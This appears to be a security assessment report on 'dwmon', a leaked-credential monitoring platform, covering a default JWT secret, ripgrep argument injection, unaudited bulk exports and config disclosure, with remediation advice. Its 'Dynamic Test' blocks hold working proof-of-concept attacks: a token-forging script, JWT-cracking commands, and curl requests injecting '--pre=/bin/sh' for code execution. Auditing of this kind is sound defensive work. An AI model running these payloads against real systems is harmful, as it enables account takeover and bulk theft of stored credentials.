# dwmon security assessment reports

[December 4 baseline](#december-4-baseline) · [December 11 delta](#december-11-delta) · [Remediation tracker](./TRACKER.md)

The December 2026 reports describe the system at scan time. The baseline numbers findings #1–#35. The delta uses D-01–D-54. The tracker records later fixes and decisions.

## December 4 baseline

**Project**: `dwmon` — Automated Dark Web Monitoring Platform (TLP:AMBER · Authorized passive monitoring)
**Generated**: 2026-12-04
**Repository / revision assessed**: `/home/ubuntu/Downloads/dwmon` @ `6584f13` (branch `main`)
**Scans completed**: IDOR, SQLi, SSRF, XSS, RCE, XXE, File Upload, Path Traversal, SSTI, JWT, Missing Auth, Business Logic, GraphQL injection

**Assessment method**: static, read-only source analysis. No production code was modified, no collectors were run, no external services were contacted, and `.env`, Telegram session, and runtime artifact contents were not inspected. No secret values are reproduced in this report.

---

### December 4 findings by severity

| Severity | Count |
|----------|-------|
| Critical | 1 |
| High     | 13 |
| Medium   | 15 |
| Low      | 6 |
| **Total confirmed findings** | **35** |

**Scans with no confirmed vulnerabilities**: SSTI (no template engine in the stack), GraphQL injection (no GraphQL technology present), SQLi (5 construction sites analysed, all parameterised), XSS (6 sink sites analysed, no HTML-injection sink reachable with attacker data), XXE (5 markup-parse sites analysed, all resolve to lxml's *HTML* parser).

The path traversal, IDOR and missing authorization scans flagged 10 items for manual review. The [remediation tracker](./TRACKER.md#manual-review) records the decisions.

The thirteen scans produced 47 entries marked `[VULNERABLE]` or `[LIKELY VULNERABLE]`. The business logic scan used `[EXPLOITABLE]` and `[LIKELY EXPLOITABLE]` for the same categories. Combining the duplicate entries listed below left 35 distinct findings.

| Merged finding | Source reports that reported it |
|---|---|
| Notification read-state global / writable by any principal, unaudited | IDOR, Missing Auth, Business Logic |
| `GET /api/v1/sources` returns full admin collector config | IDOR, Missing Auth |
| `GET /api/v1/settings` discloses webhook URL + monitoring scope | IDOR, Missing Auth |
| API-key scopes unenforced on read routes | IDOR, Missing Auth |
| API-key expiry / revocation / scope-allowlist gaps | Missing Auth, Business Logic |
| Run stage log excerpts / SSE log stream readable by `read_only` | Missing Auth (2 entries), SSRF (cross-cutting note 3) |
| Soft-deleted findings remain revealable / listable / counted | Business Logic, IDOR (2 entries) |
| Ripgrep `--pre` argument injection (Telegram sink + Secretline sink + shared unvalidated-config root cause) | RCE (3 entries) |
| Plaintext export has no audit trail | Business Logic, Missing Auth (manual-review item) |

#### Four main risks to stored credentials

The platform stores leaked credentials for authorised domains. Four findings posed the greatest risk to those credentials.

1. **Critical — a publicly committed default HS256 JWT secret** (`dev-insecure-jwt-secret-change-in-prod-32b`) with no startup guard. Any deployment that has not overridden `DWMON_JWT_SECRET` permits full token forgery and therefore bulk plaintext-credential exfiltration through `/reveal` and `/exports/*`.
2. **High — the same class of defect for the Fernet key**: `DWMON_ENCRYPTION_KEY` falls back to a per-process ephemeral key, so credentials written by a worker cannot be decrypted by the API, and every restart permanently destroys all stored plaintext.
3. **High — ripgrep `--pre` argument injection** turns an Admin "source administration" capability into arbitrary binary execution inside containers that hold `DWMON_ENCRYPTION_KEY`, `DATABASE_URL`, the Telegram session, and bind-mounted host directories.
4. **High — the read boundary is weaker than the write boundary** for the two objects that carry secrets: `GET /api/v1/sources` (Telegram `api_hash`/`api_id`/`session_path`, collector auth `headers`) and `GET /api/v1/settings` (`webhook_url`) are readable by the lowest-privilege `read_only` role and by any API key regardless of scope.

Bulk plaintext exports, manual uploads, notification suppression and source configuration changes all disclosed or changed sensitive data without writing an `audit_events` row. That left no immutable record of who performed each action, as required by AGENTS.md §1.

---

### Vulnerability index

| # | Title | Type | Severity | Endpoint / File |
|---|-------|------|----------|----------------|
| 1 | Publicly known default HS256 signing secret allows full token forgery | JWT | Critical | `backend/app/config.py:13`; `docker-compose.yml:40,67,87,112`; `backend/app/security/auth.py:41-46,59-60` |
| 2 | Ripgrep `--pre` argument injection via unvalidated source `config` enables arbitrary binary execution | RCE | High | `backend/app/collectors/telegram_channel.py:119-126,205,276-284`; `backend/app/collectors/custom/secretline.py:221,307-308`; `backend/app/api/pipeline_routers.py:36-41` |
| 3 | Bulk plaintext credential export with no audit trail, no row cap, and no rate limit | Business Logic | High | `backend/app/api/routers.py:527-581`; `backend/app/services/export_service.py:30-59` |
| 4 | `GET /api/v1/sources` returns the full Admin-only collector `config` (Telegram `api_hash`, `session_path`, auth `headers`) to any authenticated principal | IDOR / Missing Auth | High | `backend/app/api/pipeline_routers.py:169-175,74-86` |
| 5 | API-key entitlement model is advisory: scopes unenforced on read routes, `expires_at` never checked, no revocation route, arbitrary `*` scope accepted | IDOR / Missing Auth / Business Logic | High | `backend/app/api/deps.py:49-91`; `backend/app/services/auth_service.py:60-84`; `backend/app/api/schemas.py:40-43` |
| 6 | SSRF-01 — `web_bs4` collector fetches a fully admin-controlled URL with response read-back | SSRF | High | `backend/app/collectors/web_bs4.py:19-27,42,57-60,91-106` |
| 7 | Secretline download path built from unsanitized remote `data-file-id` (arbitrary file write + delete) | Path Traversal | High | `backend/app/collectors/custom/secretline.py:58,62,269,299-315` |
| 8 | SSRF-02 — `secretline` `base_url` reaches `urllib.request.OpenerDirector.open` (arbitrary scheme and host) plus an external account-registration side effect | SSRF | High | `backend/app/collectors/custom/secretline.py:110-160,218,227,237,273,276-278,291` |
| 9 | SSRF-03 — stored `webhook_url` used verbatim as an outbound POST destination with no validation | SSRF | High | `backend/app/publishers/sinks.py:41-47,74-79`; `backend/app/api/schemas.py:154` |
| 10 | SSRF-04 — Secretline mirror downloaders (`curl` / `megadl`) fetch destinations scraped from a remote page ⚠ Likely Vulnerable | SSRF | High | `backend/app/collectors/custom/secretline.py:66-78,163-210,273-301` |
| 11 | Ephemeral Fernet key fallback silently destroys credential decryptability across processes and restarts | Business Logic | High | `backend/app/config.py:12,21-25`; `backend/app/main.py:31`; `backend/app/workers/tasks.py:49` |
| 12 | Manual upload injects fabricated findings and P1 alerts with no audit trail and no size limit | Business Logic | High | `backend/app/api/pipeline_routers.py:345-381`; `backend/app/collectors/manual_upload.py:84-118` |
| 13 | Admin-configured `company_domains` is ignored by severity classification and by Telegram/Secretline scope filters | Business Logic | High | `backend/app/domain/classifiers.py:158-174,100-118`; `backend/app/collectors/telegram_channel.py:165`; `backend/app/collectors/custom/secretline.py:93` |
| 14 | No failure isolation between pipeline stages — one bad observation or webhook failure discards the whole run | Business Logic | High | `backend/app/pipeline/runner.py:108-333`; `backend/app/publishers/sinks.py:41-47` |
| 15 | Soft-deleted findings remain revealable, listable, and counted | Business Logic / IDOR | Medium | `backend/app/services/triage_service.py:33-46,85-103`; `backend/app/api/routers.py:272-323`; `backend/app/repositories/sqlalchemy.py:139-151` |
| 16 | `GET /api/v1/settings` discloses the SIEM webhook destination and monitoring scope to every authenticated principal | IDOR / Missing Auth | Medium | `backend/app/api/routers.py:459-466`; `backend/app/api/schemas.py:139-147` |
| 17 | Run stage log excerpts and the SSE log stream are readable by `read_only` principals | Missing Auth | Medium | `backend/app/api/pipeline_routers.py:282-310` |
| 18 | No JWT revocation — 8-hour tokens survive logout and admin password reset | JWT | Medium | `backend/app/security/auth.py:48-66`; `backend/app/config.py:14`; `backend/app/api/deps.py:69-78` |
| 19 | False-positive and verified-invalid findings are exported as live plaintext credentials | Business Logic | Medium | `backend/app/services/export_service.py:30-49,61-102` |
| 20 | Notification read-state is global, writable by any authenticated principal, and unaudited | IDOR / Missing Auth / Business Logic | Medium | `backend/app/api/pipeline_routers.py:313-342`; `backend/app/repositories/sqlalchemy.py:322-341`; `backend/app/db/models.py:227-241` |
| 21 | No last-admin protection and no non-empty scope validation | Business Logic | Medium | `backend/app/api/routers.py:199-269`; `backend/app/services/reclassify_service.py:44-100` |
| 22 | Severity / verification-status cross-field rules are unenforced | Business Logic | Medium | `backend/app/api/schemas.py:104-107`; `backend/app/services/triage_service.py:48-83` |
| 23 | Admin exclusion patterns are unvalidated regexes applied to untrusted content | Business Logic | Medium | `backend/app/services/reclassify_service.py:62-64,83-100`; `backend/app/domain/classifiers.py:90-97`; `backend/app/pipeline/runner.py:156` |
| 24 | Secretline dry run registers external accounts, and transient download failures permanently skip files | Business Logic | Medium | `backend/app/collectors/custom/secretline.py:110-160,212-261,294-315` |
| 25 | Cron schedule is not enforced for `web_bs4` sources (~24x request amplification) | Business Logic | Medium | `backend/app/workers/scheduler.py:18-62,65-89`; `backend/app/collectors/web_bs4.py:112-117` |
| 26 | Cron expressions are never validated server-side | Business Logic | Medium | `backend/app/api/pipeline_routers.py:44-71,203-226`; `backend/app/workers/scheduler.py:32,36,55,59,74-88` |
| 27 | Quota guard and 429/403 circuit breaker are dead code; `quota_alerts` can never fire | Business Logic | Medium | `backend/app/enrichers/quota.py:1-42`; `backend/app/enrichers/hibp.py:19-40`; `backend/app/pipeline/runner.py:191-195`; `backend/app/api/routers.py:106-120` |
| 28 | No concurrency guard on runs of the same source ⚠ Likely Vulnerable | Business Logic | Medium | `backend/app/api/pipeline_routers.py:229-262`; `backend/app/pipeline/runner.py:82-103,180-183,197-214,253-256` |
| 29 | Permanently failing sources retry forever with no backoff and flood notifications ⚠ Likely Vulnerable | Business Logic | Medium | `backend/app/workers/scheduler.py:18-40,65-89`; `backend/app/pipeline/runner.py:130-145,253-256` |
| 30 | JWT signing secret validated by length only — weak operator-chosen secrets accepted ⚠ Likely Vulnerable | JWT | Low | `backend/app/security/auth.py:41-46` |
| 31 | FastAPI documentation and OpenAPI schema are unauthenticated and directly reachable on the host ⚠ Likely Vulnerable | Missing Auth | Low | `backend/app/main.py:27,34-35`; `docker-compose.yml:46-47`; `frontend/nginx.conf:8-16` |
| 32 | OathNet HTML / ULP manual upload endpoint accepts any file type with no validation ⚠ Likely Vulnerable | File Upload | Low | `backend/app/api/pipeline_routers.py:345-381`; `backend/app/collectors/manual_upload.py:84-118`; `backend/app/services/retention_service.py:30-69` |
| 33 | Upload OathNet HTML — Analyst-level endpoint performs Admin-only source creation ⚠ Likely Vulnerable | Missing Auth | Low | `backend/app/api/pipeline_routers.py:345-381` |
| 34 | Source-kind enum and collector registry disagree | Business Logic | Low | `backend/app/domain/enums.py:40-45`; `backend/app/workers/tasks.py:33-39`; `backend/app/api/pipeline_routers.py:44-51,111,187-197` |
| 35 | Artifact retention collides on content hash and does not react to policy changes ⚠ Likely Vulnerable | Business Logic | Low | `backend/app/services/retention_service.py:30-87`; `backend/app/workers/tasks.py:86-94,101-108` |

---

### Findings

#### Critical

##### Publicly known default HS256 signing secret allows full token forgery — JWT

- **Source scan**: JWT scan
- **Classification**: Vulnerable
- **Endpoint / File**: `backend/app/config.py:13`; `docker-compose.yml:40,67,87,112`; `backend/app/security/auth.py:41-46,59-60`; `backend/app/main.py:32` → `JwtTokenProvider.decode_token` → `get_current_user` (`backend/app/api/deps.py:49-78`) → **every authenticated endpoint** in `backend/app/api/routers.py` and `backend/app/api/pipeline_routers.py`
- **Severity rationale**: Critical. This is a complete authentication bypass on any deployment that has not overridden `DWMON_JWT_SECRET`, and the platform's highest-value endpoints (`POST /findings/{id}/reveal`, `GET /exports/csv`, `GET /exports/xlsx`) return **plaintext leaked credentials** in bulk. The default value is committed to the repository in two independent places, so it is publicly known; confidentiality impact is total and no compensating control exists (no startup guard, no entropy check, no production-mode assertion).
- **Issue**:
  The HS256 signing secret falls back to a fixed string that is committed to the repository in two independent places, and nothing prevents the application from starting with it:

  ```python
  # backend/app/config.py:13
  dwmon_jwt_secret: str = "dev-insecure-jwt-secret-change-in-prod-32b"
  ```

  ```yaml
  # docker-compose.yml:40 (repeated at 67, 87, 112)
  DWMON_JWT_SECRET: ${DWMON_JWT_SECRET:-dev-insecure-jwt-secret-change-in-prod-32b}
  ```

  The compose services also declare `env_file: - path: .env / required: false`, so a deployment with no `.env` and no exported `DWMON_JWT_SECRET` boots successfully. `JwtTokenProvider.__init__` only rejects secrets shorter than 16 characters (`auth.py:42-43`); the 41-character default passes, and there is no check for the known default, no entropy requirement, and no production-mode guard. Because HS256 is symmetric, the same value both signs and verifies — anyone who knows it can mint arbitrary tokens.

- **Attack scenario**:
  1. Attacker reads `dev-insecure-jwt-secret-change-in-prod-32b` from the public repository or from the compose file on any exposed host.
  2. Attacker confirms the deployment uses the default (e.g. by attempting a forged token against `GET /api/v1/auth/me`).
  3. Attacker crafts a token with `alg: HS256`, an arbitrary `sub` (any existing user UUID, obtainable from a low-privilege session or guessed), `role: "admin"`, and a far-future `exp`, signing it with the known secret.
  4. The token passes `jwt.decode(..., algorithms=["HS256"])`; `get_current_user` loads the user row and returns it. Note that authorization uses the **database** role (`deps.py:83`), so the attacker must target an admin `sub` — but the `sub` of an admin is exposed to any read-only user via `GET /api/v1/users` only for admins, and is otherwise discoverable from audit records, run logs, or by brute-forcing the UUID space is impractical; in practice the attacker targets a known analyst/admin UUID obtained from any prior low-privilege access or from a leaked export/artifact.
  5. With an admin identity the attacker reaches `POST /api/v1/findings/{id}/reveal`, `GET /api/v1/exports/csv`, `GET /api/v1/exports/xlsx` (plaintext leaked credentials), `PATCH /api/v1/users/{id}` (password reset / role escalation / account creation), and `POST /api/v1/sources/{id}/run` (arbitrary outbound collection).

- **Impact**: Complete authentication bypass and privilege escalation on any deployment that has not overridden `DWMON_JWT_SECRET`. Because this platform stores leaked credential plaintexts, the direct consequence is bulk exfiltration of plaintext credentials via the reveal and export endpoints, plus full administrative control (user creation, password resets, source/webhook reconfiguration). Audit events would attribute the actions to the impersonated user.

- **Proof**:
  ```
  backend/app/config.py:13            dwmon_jwt_secret: str = "dev-insecure-jwt-secret-change-in-prod-32b"
  docker-compose.yml:40/67/87/112     DWMON_JWT_SECRET: ${DWMON_JWT_SECRET:-dev-insecure-jwt-secret-change-in-prod-32b}
  backend/app/security/auth.py:42-43  only guard: if len(secret) < 16: raise ValueError(...)
  backend/app/security/auth.py:59-60  jwt.decode(token, self._secret, algorithms=[self._algorithm])  # self._algorithm == "HS256"
  ```
  Contrast with the encryption key, which is at least *documented* as required: `backend/app/config.py:12` has `dwmon_encryption_key: str = ""` and a runtime fallback, whereas the JWT secret silently defaults to a **known** value with no fallback warning at all.

- **Remediation**:
  1. Remove the in-code default: make `dwmon_jwt_secret` a required setting with **no default** (`dwmon_jwt_secret: str` with a pydantic validator, or `Field(min_length=32)`), so the API/CLI fail closed at startup instead of silently using a known value.
  2. Remove the `${DWMON_JWT_SECRET:-...}` fallback from `docker-compose.yml` (use `${DWMON_JWT_SECRET:?DWMON_JWT_SECRET must be set}`) for all four backend services, and drop `required: false` on the `env_file` entry or add an explicit startup assertion.
  3. Add a startup guard that rejects the known default string and any secret under 32 bytes of entropy (e.g. `secrets.token_hex(32)` guidance already present in `.env.example`).
  4. Rotate the secret on any deployment that has ever run with the default; existing tokens become invalid once rotated.
  5. Consider migrating to an asymmetric algorithm (RS256/EdDSA) so the verification key is not the signing key.

- **Dynamic Test** (not executed — static assessment only):
  ```
  # Forge an admin token with the known default secret
  python - <<'PY'
  import jwt, time
  print(jwt.encode({"sub": "<admin-user-uuid>", "username": "admin", "role": "admin",
                    "iat": int(time.time()), "exp": int(time.time()) + 86400},
                   "dev-insecure-jwt-secret-change-in-prod-32b", algorithm="HS256"))
  PY

  curl -H "Authorization: Bearer <forged>" https://<host>/api/v1/auth/me
  curl -H "Authorization: Bearer <forged>" https://<host>/api/v1/exports/csv

  # Or confirm the secret against a captured token
  hashcat -a 0 -m 16500 captured.jwt wordlist.txt
  jwt_tool <token> -C -d wordlist.txt
  ```

- **Related context from the same scan (checks that passed)**: algorithm confusion (`alg: none`, RS256→HS256) is **not** exploitable — `jwt.decode` pins `algorithms=["HS256"]` (`auth.py:60`) and PyJWT 2.15.1 rejects any other header `alg`; signature verification is enabled at the single decode site with no `verify_signature: False` anywhere; no attacker-controlled key material (`jwk`/`jku`/`x5u`/`kid`) is read before verification; and authorization reads the role from the **database row** (`deps.py:83`), not from the token claim, so a forged token cannot escalate via a tampered `role` claim alone — it must carry a real user's `sub`.

---

#### High

##### Ripgrep `--pre` argument injection via unvalidated source `config` enables arbitrary binary execution — RCE ⚠ Likely Vulnerable

- **Source scan**: RCE scan (three entries reconciled into one finding: the Telegram sink, the Secretline sink, and the shared unvalidated-`config` root cause)
- **Classification**: Likely Vulnerable
- **Endpoint / File**:
  - Sink A: `backend/app/collectors/telegram_channel.py:119-126` (`rg_scan`), reached from `telegram_channel.py:150,152,205,276-284`
  - Sink B: `backend/app/collectors/custom/secretline.py:307-308`, pattern read at `secretline.py:221`
  - Root cause: `backend/app/api/pipeline_routers.py:36-41,44-71,178-226` (`_validate_source_config`, `SourceCreateRequest` / `SourceUpdateRequest`)
  - Triggers: `POST /api/v1/sources/{source_id}/run`, `POST /api/v1/sources/{source_id}/test` (Admin), and the ARQ job `run_source_job` (scheduler)
- **Severity rationale**: High (top of tier). The skill baseline rates command-injection RCE as Critical; this is rated High because (a) the primitive is arbitrary-**binary** execution rather than a fully arbitrary shell command line, (b) the sink is gated behind the Admin role / `admin`-scoped API key, and (c) the source scan classified it Likely rather than confirmed. It nonetheless ranks first within High on confidentiality impact: the affected containers hold `DWMON_ENCRYPTION_KEY` (all stored plaintext leaked credentials), `DATABASE_URL`, the Telegram Telethon session, and the bind-mounted `data/artifacts`, `data/scratch`, and `sessions` host directories — so a single compromised admin session or leaked admin-scoped API key escalates from "source administration" to full platform compromise.
- **Issue**: `rg_pattern` occupies the positional PATTERN slot of `rg` in a list-form `subprocess.run` call. There is no `shell=True` (so no metacharacter injection), but the value is never validated to be a regex rather than a ripgrep option. A value beginning with `--` is parsed by ripgrep as an option. ripgrep supports `--pre=<COMMAND>`, which makes ripgrep **execute that program** for every file it searches. This converts an application-level Admin into an executor of arbitrary binaries inside the `worker-fast` / `worker-heavy` / `api` containers.
- **Impact**: An authenticated Admin (or an attacker holding a stolen admin session / an admin-scoped `dwmon_` API key / DB write access to `sources.config`) gains arbitrary binary execution inside the worker and API containers, which hold `DWMON_ENCRYPTION_KEY`, the database credentials, the Telegram session, and the bind-mounted `data/artifacts`, `data/scratch`, and `sessions` host directories. This crosses the documented Admin boundary (architecture §Trust Boundaries #5 and §Privilege Levels), which only grants "source administration", not OS-level code execution. A full arbitrary-code-execution chain is available by combining this with the Admin-controlled `config["scratch_dir"]`: setting `scratch_dir` to a directory inside the process CWD (`/app`) causes attacker-controlled Telegram attachments to be downloaded under the CWD, where `--pre=sh` would then execute them as shell scripts.
- **Proof**:
  ```python
  # backend/app/api/pipeline_routers.py:36-41 — the ONLY source-config validator
  def _validate_source_config(v: dict[str, Any]) -> dict[str, Any]:
      if "exclude_filename_keywords" in v and not isinstance(v["exclude_filename_keywords"], list):
          raise ValueError(...)
      return v          # rg_pattern, scratch_dir, session_path, base_url, max_gb all pass through

  # backend/app/api/pipeline_routers.py:51,66 — config is an unconstrained dict
  class SourceCreateRequest(BaseModel):
      ...
      config: dict[str, Any] = Field(default_factory=dict)

  # backend/app/pipeline/runner.py:103,112 — merged and handed to the collector
  cfg = {**source.config, **(config_override or {})}
  col_res = await plugin.collect(cfg, dict(source.checkpoint), dry_run=dry_run)

  # Sink A — backend/app/collectors/telegram_channel.py:121-125
  subprocess.run(["rg", "-i", "-N", "--no-heading", rg_pattern, str(target)], ...)

  # Sink B — backend/app/collectors/custom/secretline.py:307
  subprocess.run(["rg", "-i", "-N", "--no-heading", rg_pattern, str(dest)],
                 capture_output=True, text=True)
  ```
  Verified locally against ripgrep 15.1.0 (same `--pre` semantics as the Debian `ripgrep` package installed by `backend/Dockerfile`): with `rg_pattern = "--pre=<cmd>"`, ripgrep consumes the token as an option, promotes the remaining positional (the target path) to the *pattern*, finds no path operands, and therefore **searches the process working directory** (`/app` in the image), executing `<cmd> <file>` once per file found. This was confirmed with a side-effect preprocessor (`PREPROC sample.txt` / `PREPROC sample2.txt` logged for both files in the CWD).
- **Remediation**:
  1. Pass the pattern after an explicit end-of-options marker so it can never be parsed as a flag: `subprocess.run(["rg", "-i", "-N", "--no-heading", "--", rg_pattern, str(target)])` — apply to **both** `telegram_channel.py:121-125` and `secretline.py:307`.
  2. Validate `rg_pattern` at the API boundary in `_validate_source_config` (`backend/app/api/pipeline_routers.py:36-41`): reject any value starting with `-`, cap its length, and compile it with `re.compile` to prove it is a regex.
  3. Replace `dict[str, Any]` with a strict per-`SourceKind` Pydantic schema for `config` and reject unknown keys.
  4. Constrain `scratch_dir` / `session_path` to the configured runtime roots (see also the path-traversal manual-review item on admin-configured filesystem roots).
  5. Pass an explicit search directory so ripgrep cannot fall back to scanning the process CWD; consider invoking ripgrep's library bindings or a pure-Python scan instead of shelling out.
  6. Consider separating the Admin role from the ability to execute collectors, or requiring a second factor for source-configuration changes, since source configuration is a de-facto code-execution capability.
- **Dynamic Test**:
  ```
  # 1. As Admin, point a telegram_channel source's config at a file inside the container CWD:
  curl -X PATCH https://<host>/api/v1/sources/<source_id> \
    -H "Authorization: Bearer <admin-jwt>" -H "Content-Type: application/json" \
    -d '{"config": {"channel": "@<channel>", "rg_pattern": "--pre=/bin/sh", "scratch_dir": "/app"}}'

  # 2. Trigger the run:
  curl -X POST https://<host>/api/v1/sources/<source_id>/run -H "Authorization: Bearer <admin-jwt>"

  # Expected: ripgrep exits after executing `/bin/sh <file>` for each file under /app; the run stage log
  # (`GET /api/v1/runs/{run_id}/stages`) will show an unusual `fetch` failure or zero rg hits, and the
  # preprocessor's side effects (e.g. a marker file, or a shell payload from the Telegram attachment)
  # will be visible inside the container.

  # Secretline variant:
  curl -X PATCH https://<host>/api/v1/sources/<source_id> \
    -H "Authorization: Bearer <admin-jwt>" -H "Content-Type: application/json" \
    -d '{"config": {"base_url": "https://secretline.top", "rg_pattern": "--pre=/bin/sh"}}'
  curl -X POST https://<host>/api/v1/sources/<source_id>/run -H "Authorization: Bearer <admin-jwt>"
  ```
- **Coverage note from the same scan (checks that passed)**: no `shell=True`, `os.system`, `os.popen`, `eval`, `exec`, `compile`, `importlib.import_module`, `__import__`, `pickle`, `marshal`, `yaml.load`, `jsonpickle`, or `shelve` usage exists anywhere in `backend/app`, `backend/alembic`, `backend/tests`, or `frontend/src`; all dynamic deserialization uses `json.loads` / `json.dumps`; `frontend/src` contains no `eval`, `new Function`, `vm.*`, dynamic `require`, or `child_process`; every `subprocess.run` call uses list form. The `7z` extraction with a caption-derived password (`telegram_channel.py:143-148`), the `curl` mediafire/megadl/pixeldrain downloads (`secretline.py:178-209`) were each verified as not command-injectable. No unauthenticated, Read-only, or Analyst path reaches any sink — the manual-upload endpoint's `config_override` supplies only `filename` and `content_bytes` to `ManualUploadCollector`, which executes no subprocesses.

---

##### Bulk plaintext credential export with no audit trail, no row cap, and no rate limit — Business Logic

- **Source scan**: Business logic scan (also recorded as a manual-review item in Authorization scan — reconciled here)
- **Classification**: Vulnerable
- **Endpoint / File**: `GET /api/v1/exports/csv`, `GET /api/v1/exports/xlsx`, `GET /api/v1/exports/xlsx-redacted` — `backend/app/api/routers.py:527-581`; `backend/app/services/export_service.py:30-59`
- **Severity rationale**: High. This is the single largest confidentiality exposure in the application: a single request returns **every** decrypted plaintext password in the platform, with no attribution. AGENTS.md §1 requires every plaintext disclosure to write an immutable `audit_events` record; the omission makes bulk exfiltration indistinguishable from normal analyst activity and therefore undetectable during incident response.
- **Issue**: The three export routes depend on `require_roles(Role.ADMIN, Role.ANALYST, scope="exports:read")` but construct `ExportService` with only `findings`, `scope_repo`, and `cipher` — no `AuditRepository` is injected and no `AuditEvent` is written. `ExportService._load_active_rows` decrypts every active finding (`FindingFilter(limit=100_000, offset=0)`) with no filter, no row cap enforced at the API, no rate limit, and no pagination. Contrast `reveal_finding_password`, which routes through `TriageService.reveal_password` and writes an `AuditEvent` with `action="reveal_password"`.
- **Impact**: An Analyst, or any holder of an `exports:read`-scoped API key, can exfiltrate every plaintext credential in the platform in a single unauthenticated-by-audit request. The audit log will show nothing, so incident response cannot distinguish a legitimate quarterly export from a compromise. Because there is no revocation path for API keys (finding #5), a leaked `exports:read` key grants permanent, untraceable bulk access. The silent `limit=100_000` truncation also means an export can appear complete while omitting rows beyond that bound.
- **Proof**:
  ```python
  # backend/app/api/routers.py:527-543 — no audit repository, no audit event
  @router.get("/exports/csv")
  async def export_csv(
      _user: User = Depends(require_roles(Role.ADMIN, Role.ANALYST, scope="exports:read")),
      session: AsyncSession = Depends(get_session),
      cipher: FernetPasswordCipher = Depends(get_cipher),
  ) -> Response:
      svc = ExportService(
          findings=SqlAlchemyFindingRepository(session),
          scope_repo=SqlAlchemyScopeRepository(session),
          cipher=cipher,
      )
      data = await svc.export_csv()
      return Response(content=data, media_type="text/csv", ...)
  ```
  ```python
  # backend/app/services/export_service.py:30-49 — decrypts everything, writes nothing
  async def _load_active_rows(self) -> tuple[list[dict[str, str]], tuple[str, ...]]:
      rule = await self._scope.get_or_create_default()
      company_domains = tuple(rule.company_domains)
      findings, _ = await self._findings.list_findings(FindingFilter(limit=100_000, offset=0))
      out: list[dict[str, str]] = []
      for f in findings:
          pw = self._cipher.decrypt(f.password_encrypted)
          out.append({... "password": pw, ...})
      return out, company_domains
  ```
  The `_user` parameter is bound but never referenced — the caller's identity is discarded. `SqlAlchemyAuditRepository` is imported in `routers.py` and used by every other mutating route, but not here.
- **Remediation**: Inject `SqlAlchemyAuditRepository` into `ExportService` (or wrap the routes) and write an `AuditEvent` with `action="export_csv" | "export_xlsx" | "export_xlsx_redacted"`, `actor=user.username`, and a diff containing row count, filters, and format. Consider requiring a re-authentication or a per-export confirmation token for the plaintext variants, enforce a server-side maximum row count with an explicit error instead of silent truncation, and rate-limit the endpoints.
- **Dynamic Test**:
  ```
  1. Authenticate as an Analyst and record the audit baseline:
       curl -sS http://localhost:8000/api/v1/audit -H "Authorization: Bearer $ADMIN_TOKEN" | jq '.total'
  2. As Analyst, pull the full plaintext CSV:
       curl -sS -OJ http://localhost:8000/api/v1/exports/csv -H "Authorization: Bearer $ANALYST_TOKEN"
  3. Confirm plaintext is present:
       head -3 leaked-credentials.csv   # expect a real password in the `password` column
  4. Re-read the audit log:
       curl -sS http://localhost:8000/api/v1/audit -H "Authorization: Bearer $ADMIN_TOKEN" \
         | jq '.items[] | select(.action | test("export"; "i"))'
     Expected (vulnerable): no matching events; `.total` unchanged from step 1.
  5. Contrast with a single reveal, which does audit:
       curl -sS -X POST http://localhost:8000/api/v1/findings/$FID/reveal -H "Authorization: Bearer $ANALYST_TOKEN"
       curl -sS http://localhost:8000/api/v1/audit -H "Authorization: Bearer $ADMIN_TOKEN" | jq '.items[0]'
     Expected: action "reveal_password" appears — proving the omission is export-specific.
  6. Optional: repeat step 2 in a tight loop to confirm there is no rate limit.
  ```

---

##### `GET /api/v1/sources` returns the full Admin-only collector `config` (Telegram `api_hash`, `session_path`, auth `headers`) to any authenticated principal — IDOR / Missing Auth

- **Source scan**: IDOR scan and Authorization scan (duplicate entries reconciled)
- **Classification**: Likely Vulnerable
- **Endpoint / File**: `GET /api/v1/sources` — `backend/app/api/pipeline_routers.py:169-175` (route), `pipeline_routers.py:74-86` (`SourceOut`); credential consumers at `backend/app/collectors/telegram_channel.py:189-206` and `backend/app/collectors/web_bs4.py:43-50`
- **Severity rationale**: High. The read boundary for this object is materially weaker than its write boundary, and the object is an explicit credential carrier. `read_only` — the lowest privilege tier — and any API key regardless of scope receive long-lived third-party secrets (Telegram `api_hash`, the Telethon session path, and outbound `Cookie`/`Authorization` headers for authenticated scraping targets). Confidentiality impact is high and the disclosure is unconditional.
- **Issue**: `list_sources` is guarded only by `Depends(get_current_user)` and returns the **entire** `config` JSON object for every source through `SourceOut` (`config: dict[str, Any]`, `checkpoint`, `quota_state`). There is no role gate and no API-key scope gate, so a `read_only` user and any API key — including one created with the default narrow scope `["findings:read"]` (`auth_service.py:71`) — receive admin-managed collector configuration that is explicitly designed to carry secrets and credentials. The paired write routes are Admin-only (`require_roles(Role.ADMIN, scope="admin")`), and the only validation applied to `config` on write is a type check on `exclude_filename_keywords` (`pipeline_routers.py:36-41`) — nothing prevents credential keys from being stored there.
- **Impact**: Disclosing that configuration to the least-privileged principal (or to a leaked, narrowly scoped API key) collapses the admin write boundary that protects the collector tier and hands an attacker the material needed to hijack the Telegram MTProto session or replay authenticated collection requests. `sast/architecture.md` lists Telegram API ID/hash and session paths under the sensitive-data inventory with the stated protection "Admin write boundary" — there is no read boundary.
- **Proof**:
  ```python
  # backend/app/api/pipeline_routers.py:169-175 — authentication only, full config returned
  @pipeline_router.get("/sources", response_model=list[SourceOut])
  async def list_sources(
      _user: User = Depends(get_current_user),      # read_only qualifies; scopes ignored
      session: AsyncSession = Depends(get_session),
  ) -> list[SourceOut]:
      rows = await SqlAlchemySourceRepository(session).list_sources()
      return [SourceOut.model_validate(r) for r in rows]

  # backend/app/api/pipeline_routers.py:74-86 — the response model serialises config verbatim
  class SourceOut(BaseModel):
      ...
      config: dict[str, Any]
      checkpoint: dict[str, Any]
      quota_state: dict[str, Any]

  # backend/app/collectors/telegram_channel.py:189-192 — config is the first source of Telegram credentials
  api_id_raw = config.get("api_id") or settings.tg_api_id or os.environ.get("TG_API_ID")
  api_hash = str(config.get("api_hash") or settings.tg_api_hash or ...)

  # backend/app/collectors/web_bs4.py:50 — arbitrary outbound request headers (Cookie / Authorization)
  headers = config.get("headers")
  ```
  Full path: route → `get_current_user` (authentication only; `request.state.api_key_scopes` is recorded at `deps.py:65` but never read on this route) → `list_sources()` → full `SourceOut` including `config`.
- **Remediation**:
  1. Introduce a redacted `SourceSummaryOut` that omits `config`/`checkpoint`/`quota_state` (or strips known-sensitive keys: `api_id`, `api_hash`, `session_path`, `headers`, `cookies`, anything matching `*token*`/`*secret*`/`*password*`) and use it for non-admin callers.
